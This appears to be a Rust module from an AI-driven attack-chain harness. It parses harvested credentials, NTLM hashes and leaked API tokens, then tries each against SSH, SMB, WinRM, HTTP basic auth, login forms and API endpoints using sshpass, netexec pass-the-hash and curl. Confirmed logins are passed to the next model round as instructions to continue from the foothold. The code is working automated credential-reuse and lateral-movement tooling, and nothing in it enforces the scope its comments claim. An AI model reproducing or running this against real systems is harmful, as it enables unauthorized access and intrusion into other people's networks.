//! Deterministic credential testing between chain rounds.
//!
//! The attack-chain loop already carries "loot" (credentials, tokens, hosts) from
//! one round to the next as free text, and asks the NEXT model call to decide
//! what to do with it. That means whether a found credential actually gets tried
//! anywhere depends on the model choosing to, in prose, inside a single reply —
//! and if it doesn't, the loop moves on having "found" a credential it never used.
//!
//! This module closes that gap deterministically: it parses the loot for
//! credential-shaped entries, tries each one against the service it names (or
//! every known service of the right kind when it doesn't), and returns a
//! structured, VERIFIED/FAILED result per attempt. That result is handed to the
//! next round as a fact ("this credential WORKS on this host over SSH, you are
//! authenticated") instead of a lead the model might act on — so the chain
//! continues from a confirmed foothold, not a hope.
//!
//! Every probe is a single authenticated connection attempt (`sshpass -p ...
//! ssh ... exit`, `netexec smb ... -u ... -p ...`), never a brute-force spray:
//! this tests credentials THIS run already produced, against hosts already in
//! scope, not a wordlist.

use serde::{Deserialize, Serialize};
use std::collections::BTreeSet;

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Credential {
    pub user: String,
    pub secret: String,
    /// Empty when the loot line did not name a host — tried against every
    /// known host of a matching service instead.
    pub host: String,
    /// `password` or `hash` (NTLM/NTHash reuse via pass-the-hash).
    pub kind: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ProbeResult {
    pub credential: Credential,
    pub service: String, // ssh | smb | winrm | http-basic | http-form
    pub host: String,
    pub verified: bool,
    /// What the harness actually ran, for the audit trail.
    pub command: String,
    /// Clipped output/evidence.
    pub evidence: String,
}

/// Parse `user:secret@host` / `user:secret` / `cred:user:pass@host` loot lines.
/// Silently skips anything that doesn't match; loot is free text and most of it
/// is not a credential.
pub fn parse_loot(loot: &[String]) -> Vec<Credential> {
    let mut out = Vec::new();
    let mut seen = BTreeSet::new();
    for raw in loot {
        let l = raw.trim();
        let lo = l.to_ascii_lowercase();
        // A bare secret with no username — an API key or bearer token lifted
        // from a sourcemap, a leaked `.env`, a response header. Tested against
        // the target's own API (service "bearer"), never against a password
        // field.
        let token_prefix = ["token:", "apikey:", "api_key:", "bearer:"].iter().find(|p| lo.starts_with(**p)).map(|p| p.len());
        if let Some(plen) = token_prefix {
            let rest = &l[plen..];
            let (val, host) = match rest.rsplit_once('@') {
                Some((v, h)) if !sanitize_host(h).is_empty() => (v.trim().to_string(), sanitize_host(h)),
                _ => (rest.trim().to_string(), String::new()),
            };
            if val.len() >= 8 && val.len() <= 2048 && !val.contains('<') && !val.contains('>') && !val.contains(' ') {
                let key = format!("token:{val}@{host}");
                if seen.insert(key) {
                    out.push(Credential { user: String::new(), secret: val, host, kind: "token".into() });
                }
            }
            continue;
        }
        // Other loot shapes the chain loop also produces — never credentials.
        if ["host:", "endpoint:", "url:", "access:", "secret-file:", "key:", "note:"].iter().any(|p| lo.starts_with(p)) {
            continue;
        }
        let l = l.strip_prefix("cred:").or_else(|| l.strip_prefix("credential:")).unwrap_or(l);
        let is_hash = l.to_ascii_lowercase().contains("hash") || l.to_ascii_lowercase().contains("ntlm");
        // Split on the LAST '@' only, and only when what follows it actually
        // sanitizes to a host — a password containing '@' must not be mistaken
        // for a user@host separator.
        let (body, host) = match l.rsplit_once('@') {
            Some((b, h)) if !sanitize_host(h).is_empty() => (b, sanitize_host(h)),
            _ => (l, String::new()),
        };
        let Some((user, secret)) = body.split_once(':') else { continue };
        let user = user.trim().trim_start_matches("user=").to_string();
        let secret = secret.trim().to_string();
        if user.is_empty() || secret.is_empty() || user.len() > 128 || secret.len() > 256 {
            continue;
        }
        // Reject anything that still looks like a template/placeholder.
        if secret.contains('<') || secret.contains('>') || secret == "pass" || secret == "password" {
            continue;
        }
        let host = sanitize_host(&host);
        let key = format!("{user}:{secret}@{host}");
        if seen.insert(key) {
            out.push(Credential { user, secret, host, kind: if is_hash { "hash".into() } else { "password".into() } });
        }
    }
    out
}

/// A shell-safe-ish host/IP: alnum, dot, dash, colon only, AND it must contain a
/// '.' or ':' — a bare alphanumeric word is not distinguishable from the tail of
/// a password and must not be treated as a hostname.
fn sanitize_host(h: &str) -> String {
    let h = h.trim().trim_end_matches(['/', ')', ']', ',', '.']);
    if h.is_empty()
        || !h.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | ':'))
        || !h.contains(['.', ':'])
    {
        return String::new();
    }
    h.to_string()
}

fn sq(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

/// Hosts a web probe or recon mentioned, by scanning `recon` and `endpoints` for
/// bare IPs/hosts. Used when a credential's loot line didn't name one.
pub fn known_hosts(recon: &str, endpoints: &[String]) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let ip_re = regex::Regex::new(r"\b(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\b").unwrap();
    for cap in ip_re.captures_iter(recon) {
        let h = cap[1].to_string();
        if !out.contains(&h) {
            out.push(h);
        }
    }
    for e in endpoints {
        if let Some(h) = sanitize_host(e.trim_start_matches("host:")).into() {
            if !h.is_empty() && !out.contains(&h) {
                out.push(h);
            }
        }
    }
    out.truncate(20);
    out
}

/// Build the probe command for one (credential, host, service). `timeout_secs`
/// bounds a single connection attempt.
fn probe_command(c: &Credential, host: &str, service: &str, timeout_secs: u64) -> Option<(String, String)> {
    match service {
        "ssh" if c.kind == "password" => Some((
            "sshpass".into(),
            format!(
                "sshpass -p {sec} ssh -o StrictHostKeyChecking=no -o ConnectTimeout={t} -o BatchMode=no {u}@{h} 'echo NS_AUTH_OK; id; hostname' 2>&1",
                sec = sq(&c.secret), t = timeout_secs, u = sq(&c.user), h = sq(host)
            ),
        )),
        "smb" => Some((
            "netexec".into(),
            if c.kind == "hash" {
                format!("netexec smb {h} -u {u} -H {sec} --timeout {t} 2>&1", h = sq(host), u = sq(&c.user), sec = sq(&c.secret), t = timeout_secs)
            } else {
                format!("netexec smb {h} -u {u} -p {sec} --timeout {t} 2>&1", h = sq(host), u = sq(&c.user), sec = sq(&c.secret), t = timeout_secs)
            },
        )),
        "winrm" => Some((
            "netexec".into(),
            format!("netexec winrm {h} -u {u} -p {sec} --timeout {t} 2>&1", h = sq(host), u = sq(&c.user), sec = sq(&c.secret), t = timeout_secs),
        )),
        "http-basic" if c.kind == "password" => Some((
            "curl".into(),
            format!(
                "curl -s -o /dev/null -w '%{{http_code}}' -m {t} -u {u}:{sec} https://{h}/ 2>&1",
                t = timeout_secs, u = sq(&c.user), sec = sq(&c.secret), h = host
            ),
        )),
        // A login FORM: no API to ask "was this accepted", so the signal is a
        // Set-Cookie (a session got created) with no visible failure text in
        // the body, against each common login path in turn.
        "http-form" if c.kind == "password" => Some((
            "curl".into(),
            format!(
                "for p in /login /api/login /signin /Account/Login /auth/login /user/login; do \
                   body=$(mktemp); \
                   resp=$(curl -s -D - -m {t} -o \"$body\" -X POST \"https://{h}$p\" \
                     --data-urlencode {u_field} --data-urlencode {p_field} \
                     --data-urlencode {e_field} \
                     -w 'HTTPCODE:%{{http_code}} EFFURL:%{{url_effective}}' 2>&1); \
                   code=$(echo \"$resp\" | grep -oE 'HTTPCODE:[0-9]+' | cut -d: -f2); \
                   eff=$(echo \"$resp\" | grep -oE 'EFFURL:\\S+' | cut -d: -f2-); \
                   cookie=$(echo \"$resp\" | grep -ic '^set-cookie:'); \
                   errtext=$(grep -ic -E 'invalid|incorrect|denied|failed|error' \"$body\" 2>/dev/null); \
                   echo \"PATH=$p CODE=$code EFF=$eff COOKIE=$cookie ERR=$errtext\"; \
                   rm -f \"$body\"; \
                 done",
                t = timeout_secs, h = host,
                u_field = sq(&format!("username={}", c.user)), p_field = sq(&format!("password={}", c.secret)), e_field = sq(&format!("email={}", c.user)),
            ),
        )),
        // A bearer token / API key lifted from a sourcemap, `.env`, or a
        // response header: tried as both an `Authorization: Bearer` and an
        // `X-Api-Key` header against a short list of common authenticated
        // endpoints. A 200 where an unauthenticated request would 401/403 is
        // the signal; it never guesses at a login form.
        "bearer" if c.kind == "token" => Some((
            "curl".into(),
            format!(
                "for p in /api/me /api/user /api/v1/me /api/account /api/whoami /; do \
                   b=$(curl -s -o /dev/null -w '%{{http_code}}' -m {t} -H 'Authorization: Bearer {sec}' \"https://{h}$p\" 2>&1); \
                   a=$(curl -s -o /dev/null -w '%{{http_code}}' -m {t} -H 'X-Api-Key: {sec}' \"https://{h}$p\" 2>&1); \
                   echo \"PATH=$p BEARER=$b APIKEY=$a\"; \
                 done",
                t = timeout_secs, h = host, sec = sanitize_header_value(&c.secret),
            ),
        )),
        _ => None,
    }
}

/// A token is already shape-validated by `parse_loot`; this only strips
/// anything that would break out of the header value in the shell command.
fn sanitize_header_value(s: &str) -> String {
    s.chars().filter(|c| c.is_ascii_graphic() && *c != '\'' && *c != '"').collect()
}

fn success_from_output(service: &str, out: &str) -> bool {
    let lo = out.to_ascii_lowercase();
    match service {
        "ssh" => lo.contains("ns_auth_ok"),
        "smb" | "winrm" => lo.contains("[+]") && !lo.contains("[-]"),
        "http-basic" => out.trim() == "200" || out.trim() == "204",
        "http-form" => out.lines().any(|l| {
            let cookie = field(l, "COOKIE=").and_then(|v| v.parse::<u32>().ok()).unwrap_or(0);
            let err = field(l, "ERR=").and_then(|v| v.parse::<u32>().ok()).unwrap_or(1);
            let code = field(l, "CODE=").unwrap_or_default();
            cookie > 0 && err == 0 && matches!(code.as_str(), "200" | "302" | "303")
        }),
        "bearer" => out.lines().any(|l| field(l, "BEARER=").as_deref() == Some("200") || field(l, "APIKEY=").as_deref() == Some("200")),
        _ => false,
    }
}

/// Pull `KEY=value` out of one space-separated report line.
fn field(line: &str, key: &str) -> Option<String> {
    line.split_whitespace().find_map(|tok| tok.strip_prefix(key)).map(|v| v.to_string())
}

/// Run one probe via `runner` (a shell-command executor), honest about whether
/// the needed tool exists. `runner` returns `None` when the tool is missing or
/// the command failed to even start — NOT when the credential was rejected
/// (that is a normal `Some(output)` with a failure marker in it).
pub async fn probe<F, Fut>(c: &Credential, host: &str, service: &str, timeout_secs: u64, runner: F) -> Option<ProbeResult>
where
    F: FnOnce(String) -> Fut,
    Fut: std::future::Future<Output = Option<String>>,
{
    let (_tool, cmd) = probe_command(c, host, service, timeout_secs)?;
    let out = runner(cmd.clone()).await?;
    let verified = success_from_output(service, &out);
    Some(ProbeResult {
        credential: c.clone(),
        service: service.to_string(),
        host: host.to_string(),
        verified,
        command: cmd,
        evidence: out.chars().take(600).collect(),
    })
}

/// Services worth trying for a credential: the one its loot line named, or
/// every candidate service when it named none.
pub fn services_for(c: &Credential) -> Vec<&'static str> {
    match c.kind.as_str() {
        "hash" => vec!["smb", "winrm"],
        "token" => vec!["bearer"],
        _ => vec!["ssh", "smb", "winrm", "http-basic", "http-form"],
    }
}

/// Loot lines to carry into the NEXT round: a confirmed access fact for every
/// verified probe, so the next model call starts from "you are authenticated"
/// rather than "here is a credential, maybe try it".
pub fn verified_loot(results: &[ProbeResult]) -> Vec<String> {
    results
        .iter()
        .filter(|r| r.verified)
        .map(|r| if r.credential.kind == "token" {
            format!("access:{} via {} — VERIFIED, the leaked token/API-key {} is live, authenticate with it and continue from this foothold",
                r.host, r.service, r.credential.secret)
        } else {
            format!("access:{}@{} via {} — VERIFIED, authenticate with user={} secret={} and continue from this foothold",
                r.credential.user, r.host, r.service, r.credential.user, r.credential.secret)
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_credential_shaped_loot_and_skips_everything_else() {
        let loot = vec![
            "cred:admin:S3cr3t!@10.0.0.5".to_string(),
            "svc_sql:P@ssw0rd123".to_string(),
            "token:eyJabc".to_string(),
            "host:10.0.0.9".to_string(),
            "user=bob:<password>".to_string(),
        ];
        let creds = parse_loot(&loot);
        assert_eq!(creds.len(), 2);
        assert_eq!(creds[0], Credential { user: "admin".into(), secret: "S3cr3t!".into(), host: "10.0.0.5".into(), kind: "password".into() });
        assert_eq!(creds[1].user, "svc_sql");
        assert!(creds[1].host.is_empty());
    }

    #[test]
    fn duplicate_loot_lines_are_deduped() {
        let loot = vec!["cred:a:b@h".to_string(), "cred:a:b@h".to_string()];
        assert_eq!(parse_loot(&loot).len(), 1);
    }

    #[test]
    fn a_hash_is_classified_for_pass_the_hash_services_only() {
        let creds = parse_loot(&vec!["cred:admin:aad3b435b51404eeaad3b435b51404ee_hash@10.0.0.5".to_string()]);
        assert_eq!(creds[0].kind, "hash");
        assert_eq!(services_for(&creds[0]), vec!["smb", "winrm"]);
    }

    #[test]
    fn hosts_are_found_in_recon_text() {
        let hosts = known_hosts("scan found 10.0.0.5 and 10.0.0.9 (dc01)", &[]);
        assert_eq!(hosts, vec!["10.0.0.5", "10.0.0.9"]);
    }

    #[tokio::test]
    async fn a_successful_ssh_probe_is_verified_and_a_rejected_one_is_not() {
        let c = Credential { user: "root".into(), secret: "hunter2".into(), host: "10.0.0.5".into(), kind: "password".into() };
        let ok = probe(&c, "10.0.0.5", "ssh", 5, |_cmd| async { Some("NS_AUTH_OK\nuid=0(root)\nhost01".to_string()) }).await.unwrap();
        assert!(ok.verified);
        let bad = probe(&c, "10.0.0.5", "ssh", 5, |_cmd| async { Some("Permission denied (publickey,password)".to_string()) }).await.unwrap();
        assert!(!bad.verified);
    }

    #[tokio::test]
    async fn a_missing_tool_yields_no_result_not_a_false_negative() {
        let c = Credential { user: "a".into(), secret: "b".into(), host: "h".into(), kind: "password".into() };
        assert!(probe(&c, "h", "ssh", 5, |_| async { None }).await.is_none());
    }

    #[test]
    fn verified_loot_carries_the_secret_forward_as_a_confirmed_foothold() {
        let r = ProbeResult { credential: Credential { user: "admin".into(), secret: "S3cr3t!".into(), host: "".into(), kind: "password".into() },
                               service: "ssh".into(), host: "10.0.0.5".into(), verified: true, command: String::new(), evidence: String::new() };
        let unverified = ProbeResult { verified: false, ..r.clone() };
        let loot = verified_loot(&[r, unverified]);
        assert_eq!(loot.len(), 1);
        assert!(loot[0].contains("VERIFIED") && loot[0].contains("secret=S3cr3t!"));
    }
}
